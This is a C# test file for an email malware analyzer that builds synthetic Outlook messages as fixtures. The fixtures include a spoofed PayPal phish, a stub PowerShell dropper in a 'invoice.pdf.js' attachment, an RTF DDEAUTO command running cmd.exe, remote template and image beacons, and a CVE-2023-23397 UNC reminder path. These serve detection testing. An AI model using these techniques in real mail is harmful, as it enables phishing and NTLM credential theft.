using System.Buffers.Binary;
using System.Security.Cryptography;
using System.Text;
using NineLives.Core.Models;
using NineLives.Core.Services;
using Xunit;

namespace NineLives.Tests;

public sealed class OutlookMessageTests
{
    private const string Dropper = "s.Run('powershell -enc AAAA')";

    private static readonly StaticArtifactAnalyzer Analyzer = new(new IocExtractor());

    // The body of an HTML email as Outlook writes it: tags in \htmltag groups, and RTF-only parts between \htmlrtf commands
    private const string RichBody =
        """{\rtf1\ansi\ansicpg1252\fromhtml1 {\fonttbl{\f0 Arial;}}{\*\htmltag84 <a href="https://paypal-login.invalid/verify?a=1&amp;b=2">}\htmlrtf {\field{\*\fldinst{HYPERLINK "https://ignored.invalid/"}}\htmlrtf0 https://www.paypal.com/{\*\htmltag92 </a>}\htmlrtf }\htmlrtf0 \par Gr\'fc\u223 ?e \{x\}}""";

    private static readonly Node[] Phish =
    [
        Text("001A", "IPM.Note"),
        Text("0037", "Your account is limited"),
        Text("007D", "Authentication-Results: spf=fail (sender IP is 203.0.113.9); dmarc=fail\r\nFrom: \"PayPal Support\" <support@paypal.com>\r\nTo: ana@contoso.com\r\n"),
        Text("1035", "<1@paypal.com>"),
        new("__substg1.0_10090102", Compress(RichBody)),
        new("__attach_version1.0_#00000000", Children: [Text("3707", "invoice.pdf.js"), new("__substg1.0_37010102", Encoding.UTF8.GetBytes(Dropper))])
    ];

    [Fact]
    public void OutlookMessage_IsReadLikeAnyOtherEmail()
    {
        var result = Analyzer.Analyze("report.msg", Write(Phish));

        Assert.Equal(("Outlook Email Message", ThreatVerdict.Malicious), (result.DetectedFileType, result.Verdict));
        Assert.Equal(new EmailSummary("\"PayPal Support\" <support@paypal.com>", null, "Your account is limited", "spf=fail dmarc=fail") { Text = "https://www.paypal.com/ Grüße {x}", MessageId = "<1@paypal.com>", SenderAddress = "support@paypal.com", Recipients = "ana@contoso.com" }, result.Email);
        Assert.Equal(["NL-MAIL-001", "NL-MAIL-003", "NL-MAIL-005"], result.MatchedRules.Select(r => r.RuleId));
        Assert.Contains(result.CarvedIocs, i => i.Value == "https://paypal-login.invalid/verify?a=1&b=2");
        Assert.DoesNotContain(result.CarvedIocs, i => i.Value.Contains("ignored") || i.Value.Contains("contoso"));
        var attachment = Assert.Single(result.Attachments!);
        Assert.Equal("invoice.pdf.js", attachment.FileName);
        Assert.Equal(Convert.ToHexStringLower(SHA256.HashData(Encoding.UTF8.GetBytes(Dropper))), attachment.Sha256);
    }

    [Fact]
    public void MessageForwardedInsideAnOutlookMessage_IsAnalysedToo()
    {
        var report = Write([
            Text("001A", "IPM.Note"), Text("0037", "Is this real?"), Text("0C1A", "Ana"), Text("0C1F", "/O=CONTOSO/CN=ANA"), Text("5D01", "ana@contoso.com"), Text("0E04", "Service Desk; Bo"),
            Text("1000", "Please check. " + new string('x', 6000)), // long enough for sectors of its own
            new("__attach_version1.0_#00000000", Children: [new("__substg1.0_3701000D", Children: Phish)])
        ]);

        var result = Analyzer.Analyze("ticket.msg", report);

        Assert.Equal(("\"Ana\" <ana@contoso.com>", "Service Desk; Bo"), (result.Email!.From, result.Email.Recipients));
        Assert.Equal(["ticket.msg", "forwarded-message.msg", "invoice.pdf.js"], result.WithAttachments().Select(a => a.FileName));
        Assert.Equal(ThreatVerdict.Malicious, result.Verdict);
        Assert.Contains(result.CarvedIocs, i => i.Value.StartsWith("https://paypal-login.invalid/", StringComparison.Ordinal));
    }

    [Fact]
    public void MessagesInMessages_AreReadUpToALimit()
    {
        static Node[] Mail(int depth) => [Text("001A", "IPM.Note"), Text("0037", $"Level {depth}"), Text("1000", "Our garden opens in March."),
            .. depth == 0 ? Array.Empty<Node>() : [new Node("__attach_version1.0_#00000000", Children: [new("__substg1.0_3701000D", Children: Mail(depth - 1))])]];

        Assert.Equal(ThreatVerdict.Benign, Analyzer.Analyze("a.msg", Write(Mail(2))).Verdict);
        Assert.Contains(Analyzer.Analyze("a.msg", Write(Mail(7))).WithAttachments().SelectMany(a => a.Findings), f => f.Contains("levels of forwarded emails") && AnalysisGap.IsIn(f));
        Assert.True(OutlookMessage.Read(CompoundFile.Open(Write(Mail(7)))!, new AnalysisBudget())!.Attachments[0].Message!.Attachments[0].Message!.Attachments[0].Message!.Attachments[0].Message!.IsIncomplete);
    }

    /// <summary>An attachment can be a link to the cloud or an object, neither of which has data of its own.</summary>
    [Fact]
    public void AttachmentWithoutContent_IsNotLeftOut()
    {
        Node[] Mail(params Node[] attachment) => [Text("001A", "IPM.Note"), Text("0037", "Hello"), Text("1000", "See attachment"), new("__attach_version1.0_#00000000", Children: attachment)];

        var cloud = Analyzer.Analyze("a.msg", Write(Mail(Text("3707", "Invoice.pdf"), Text("370D", "https://files.phish-test.sbs/invoice"))));
        Assert.Equal(ThreatVerdict.Unknown, cloud.Verdict);
        Assert.Contains(cloud.CarvedIocs, i => i.Value == "https://files.phish-test.sbs/invoice");
        Assert.Contains(cloud.Findings, f => f.Contains("Invoice.pdf") && AnalysisGap.IsIn(f));

        byte[] packed = [0, 0, 0, 0, 2, 0, .. "run.ps1\0C:\\a\0"u8, 0, 0, 3, 0, 1, 0, 0, 0, 0, .. BitConverter.GetBytes(Dropper.Length), .. Encoding.ASCII.GetBytes(Dropper)];
        var program = Analyzer.Analyze("a.msg", Write(Mail(new Node("__substg1.0_3701000D", Children: [new("\u0001Ole10Native", packed)]))));
        Assert.Equal(["a.msg", "embedded object", "run.ps1"], program.WithAttachments().Select(a => a.FileName));
        Assert.NotEqual(ThreatVerdict.Benign, program.Verdict);

        // An empty stream or other content does not change where it leads
        Assert.All([[], Encoding.ASCII.GetBytes("Nothing to see")], (byte[] content) => Assert.All(["https://files.phish-test.sbs/invoice", @"\\files.phish-test.sbs\share\a.js"], path =>
        {
            var reference = Analyzer.Analyze("a.msg", Write(Mail(Text("3707", "Invoice.pdf"), Text("370D", path), new Node("__substg1.0_37010102", content))));
            Assert.Contains(reference.Findings, f => f.Contains("Invoice.pdf") && AnalysisGap.IsIn(f));
        }));
        byte[] stored = [.. new byte[8], 3, 0, 5, 0x37, 6, 0, 0, 0, 1, 0, 0, 0, 0, 0, 0, 0];
        Assert.Equal(ThreatVerdict.Benign, Analyzer.Analyze("a.msg", Write(Mail(Text("3707", "a.txt"), Text("370D", "https://intranet.contoso.com/a.txt"), new Node("__substg1.0_37010102", "Hello"u8.ToArray()), new Node("__properties_version1.0", stored)))).Verdict);

        Assert.Equal(ThreatVerdict.Unknown, Analyzer.Analyze("a.msg", Write(Mail(new Node("__substg1.0_3701000D", Children: [new("Something", [1])])))).Verdict);
    }

    /// <summary>Outlook decides which body and which form of an attachment it shows, so all of them count.</summary>
    [Fact]
    public void EveryFormOfAMessage_IsRead()
    {
        const string rich = @"{\rtf1\ansi {\field{\*\fldinst{HYPERLINK ""https://collect.phish-test.sbs/a""}}{\fldrslt https://login.microsoftonline.com/}}}";
        foreach (var other in new[] { new Node("empty", []), Text("1000", "Hello Ana"), Text("1013", "<p>Hello Ana</p>") })
        {
            var result = Analyzer.Analyze("a.msg", Write([Text("001A", "IPM.Note"), Text("0037", "Hello"), other, new("__substg1.0_10090102", Compress(rich))]));
            Assert.Contains(result.CarvedIocs, i => i.Value == "https://collect.phish-test.sbs/a");
            Assert.Equal(ThreatVerdict.Suspicious, result.Verdict);
        }

        byte[] packed = [0, 0, 0, 0, 2, 0, .. "run.js\0C:\\a\0"u8, 0, 0, 3, 0, 1, 0, 0, 0, 0, .. BitConverter.GetBytes(Dropper.Length), .. Encoding.ASCII.GetBytes(Dropper)];
        var both = Analyzer.Analyze("a.msg", Write([Text("001A", "IPM.Note"), Text("1000", "Hello"), new("__ATTACH_version1.0_#00000000", Children:
            [Text("3707", "note.txt"), new("__substg1.0_37010102", [65]), new("__substg1.0_3701000D", Children: [new("\u0001Ole10Native", packed)])])]));
        Assert.Equal(["note.txt", "note.txt", "run.js"], both.WithAttachments().Skip(1).Select(a => a.FileName).Order(StringComparer.Ordinal));

        // A picture does not say anything about what else is in the object
        Node[] macros = [new("WordDocument", new byte[5000]), new("Macros", Children: [new("VBA", Children: [new("_VBA_PROJECT", new byte[50])])])];
        Assert.All([[], [new("CONTENTS", Picture)], [new("\u0001Ole10Native", [0, 0, 0, 0, 2, 0, .. "a.txt\0a\0"u8, 0, 0, 3, 0, 1, 0, 0, 0, 0, 1, 0, 0, 0, 65])]], (Node[] decoy) =>
        {
            var word = Analyzer.Analyze("a.msg", Write([Text("001A", "IPM.Note"), Text("1000", "Hello"), new("__attach_version1.0_#00000000", Children: [new("__substg1.0_3701000D", Children: [.. macros, .. decoy])])]));
            Assert.Contains(Assert.Single(word.Attachments!).MatchedRules, r => r.RuleId == "NL-YARA-014");
        });

        // An empty file and a picture from the clipboard are nothing unusual
        var text = Text("1000", string.Concat(Enumerable.Repeat("Our garden opens in March. ", 80)));
        Assert.Equal(ThreatVerdict.Benign, Analyzer.Analyze("a.msg", Write([Text("001A", "IPM.Note"), text, new("__attach_version1.0_#00000000", Children: [Text("3707", "a.txt"), new("__substg1.0_37010102", [])]),
            new("__attach_version1.0_#00000001", Children: [new("__substg1.0_3701000D", Children: [new("CONTENTS", Picture), new("\u0003ObjInfo", [0, 0])])])])).Verdict);
    }

    /// <summary>The text of a message without HTML is a document that Word shows, with everything a document can do.</summary>
    [Theory]
    [InlineData(@"{\field{\*\fldinst DDEAUTO cmd.exe ""/c calc""}{\fldrslt x}}", "NL-YARA-020")]
    [InlineData(@"{\*\template https://collect.phish-test.sbs/t.dotm}", "NL-YARA-016")]
    [InlineData(@"{\field{\*\fldinst HYPERLINK ""https://collect.phish-test.sbs/a""}{\fldrslt https://login.microsoftonline.com/}}", "NL-MAIL-003")]
    [InlineData(@"{\field{\*\fldinst HYPERLINK ""https://collect.phish-test.sbs/a""}{\fldrslt https://login.microsoftonline.com/}}\fromhtml0", "NL-MAIL-003")]
    [InlineData(@"{\field{\*\fldinst HYPERLINK ""https://collect.phish-test.sbs/a""}{\fldrslt https://login.microsoftonline.com/}}{\*\htmltag}\fromhtml1", "NL-MAIL-003")]
    public void RichTextOfAMessage_IsReadLikeADocument(string body, string rule)
    {
        Node[] Mail(params Node[] more) => [Text("001A", "IPM.Note"), Text("0037", "Hello"), new("__substg1.0_10090102", Compress($@"{{\rtf1\ansi Dear Ana, {body}}}")), .. more];

        // The same address in another body is no reason to leave it out here
        Assert.All([Mail(), Mail(Text("1000", "Dear Ana")), Mail(Text("1013", "<p>Dear Ana <a href='https://collect.phish-test.sbs/a'>read more</a>"))], mail =>
            Assert.Contains(Analyzer.Analyze("a.msg", Write(mail)).MatchedRules, r => r.RuleId == rule));
    }

    [Fact]
    public void RichTextOfAMessage_ReportsWhatIsHiddenOrMissing()
    {
        static StaticArtifactAnalysisResult With(string body) => Analyzer.Analyze("a.msg", Write([Text("001A", "IPM.Note"), Text("1000", "Hello"), new("__substg1.0_10090102", Compress($@"{{\rtf1\ansi {body}}}"))]));

        Assert.Equal(ThreatVerdict.Unknown, With(@"{\object{\*\objdata 0105000002}}").Verdict);
        Assert.Contains(With(@"{\object{\*\objdata 01{\*\x 02}05}}").Findings, f => f.Contains("interrupted by commands"));
        Assert.Contains(With(@"{\field{\*\fldinst INCLUDEPICTURE ""https://collect.phish-test.sbs/p.png"" \\d}}").CarvedIocs, i => i.Value == "https://collect.phish-test.sbs/p.png");
    }

    /// <summary>A long address next to thousands of links must not be stored once for each of them.</summary>
    [Fact]
    public void ManyLinksInAMessage_TakeLittleMemory()
    {
        var rich = $@"{{\rtf1 {string.Concat(Enumerable.Repeat($@"{{\field{{\*\fldinst HYPERLINK ""https://a.example/{new string('a', 30_000)}""}}{string.Concat(Enumerable.Repeat(@"{\fldrslt a}", 1900))}}}", 1))}}}";
        var message = Write([Text("001A", "IPM.Note"), new("__substg1.0_10090102", Compress(rich))]);
        var before = GC.GetAllocatedBytesForCurrentThread();

        Analyzer.Analyze("a.msg", message);

        Assert.InRange(GC.GetAllocatedBytesForCurrentThread() - before, 0, 100_000_000);
    }

    /// <summary>CVE-2023-23397. The number of the property is only known from a list in the message.</summary>
    [Fact]
    public void SoundOfAReminder_IsFound()
    {
        const string server = @"\\files.phish-test.sbs\share\a.wav";
        static StaticArtifactAnalysisResult With(string property, string value, bool isListed) => Analyzer.Analyze("a.msg", Write([Text("001A", "IPM.Appointment"), Text("1000", "Our garden opens in March."), Text(property, value),
            .. isListed ? [new Node("__nameid_version1.0", Children: [new("__substg1.0_00030102", [0x01, 0x85, 0, 0, 6, 0, 0, 0, 0x1F, 0x85, 0, 0, 6, 0, 2, 0])])] : Array.Empty<Node>()]));

        Assert.Contains(With("8002", server, isListed: true).MatchedRules, r => r.RuleId == "NL-MAIL-008" && r.MatchedIndicators.Contains(server));
        Assert.Contains(With("8001", server, isListed: false).MatchedRules, r => r.RuleId == "NL-MAIL-008");
        Assert.Equal(ThreatVerdict.Benign, With("8002", "reminder.wav", isListed: true).Verdict);
        Assert.Equal(ThreatVerdict.Benign, With("8003", server, isListed: true).Verdict);

        // The same number as the name of another property
        var other = Analyzer.Analyze("a.msg", Write([Text("001A", "IPM.Appointment"), Text("1000", "Our garden opens in March."), Text("8002", server), new Node("__nameid_version1.0", Children: [new("__substg1.0_00030102", [0x1F, 0x85, 0, 0, 7, 0, 2, 0])])]));
        Assert.Equal(ThreatVerdict.Benign, other.Verdict);
    }

    [Fact]
    public void OtherCompoundFiles_AreNotMistakenForMessages()
    {
        var result = Analyzer.Analyze("old.doc", Write([new("WordDocument", new byte[5000]), new("_VBA_PROJECT", new byte[100])]));

        Assert.Equal("OLE2 Compound Document / MSI", result.DetectedFileType);
        Assert.Contains(result.MatchedRules, r => r.RuleId == "NL-YARA-014");
    }

    [Theory] // The examples of the specification, MS-OXRTFCP section 3
    [InlineData("2d0000002b0000004c5a4675f1c5c7a703000a007263706731323542320af32068656c090020627705b06c647d0a800fa0", "{\\rtf1\\ansi\\ansicpg1252\\pard hello world}\r\n")]
    [InlineData("1a0000001c0000004c5a4675e2d44b51410004205758595a0d6e7d010eb0", "{\\rtf1 WXYZWXYZWXYZWXYZWXYZ}")]
    public void CompressedRichText_IsDecompressed(string compressed, string expected) =>
        Assert.Equal(expected, RtfText.Decompress(Convert.FromHexString(compressed)));

    [Fact]
    public void RichText_GivesTheHtmlItWasMadeFrom()
    {
        var (text, isHtml) = RtfText.Read(RichBody);

        Assert.True(isHtml);
        Assert.Equal("<a href=\"https://paypal-login.invalid/verify?a=1&amp;b=2\">https://www.paypal.com/</a>\nGrüße {x}", text.Trim());
    }

    [Fact]
    public void DamagedMessages_AreReadQuicklyAndWithoutFailing()
    {
        var message = Write(Phish);
        var random = new Random(1);
        var clock = TimeLimit.Start();
        for (var round = 0; round < 1500; round++)
        {
            var damaged = (byte[])message.Clone();
            for (var i = 0; i < 1 + (round % 40); i++)
            {
                // Mostly in the header and the tables, where damage does the most
                damaged[random.Next(8, random.Next(3) == 0 ? damaged.Length : 2048)] = (byte)(random.Next(4) == 0 ? 0xFF : random.Next(256));
            }

            Analyzer.Analyze("a.msg", round % 5 == 0 ? damaged.AsSpan(0, random.Next(damaged.Length)) : damaged);
        }

        TimeLimit.Check(clock, seconds: 10);
    }

    /// <summary>A picture from the clipboard, 4 by 4 pixels.</summary>
    private static readonly byte[] Picture = [40, 0, 0, 0, 4, 0, 0, 0, 4, 0, 0, 0, 1, 0, 24, 0, .. new byte[72]];

    private static Node Text(string property, string value) => new($"__substg1.0_{property}001F", Encoding.Unicode.GetBytes(value));

    /// <summary>Valid compressed RTF that uses no references: a zero byte announces eight plain bytes.</summary>
    private static byte[] Compress(string rtf)
    {
        var bytes = Encoding.Latin1.GetBytes(rtf).Chunk(8).SelectMany(chunk => chunk.Prepend((byte)0)).ToArray();
        var header = new byte[16];
        BinaryPrimitives.WriteInt32LittleEndian(header, bytes.Length + 12);
        BinaryPrimitives.WriteInt32LittleEndian(header.AsSpan(4), rtf.Length);
        "LZFu"u8.CopyTo(header.AsSpan(8));
        return [.. header, .. bytes];
    }

    private static byte[] Write(Node[] nodes) => CompoundFileWriter.Write([.. nodes, .. nodes[0].Name.StartsWith("__", StringComparison.Ordinal) ? [new Node("__properties_version1.0", new byte[32])] : Array.Empty<Node>()]);
}
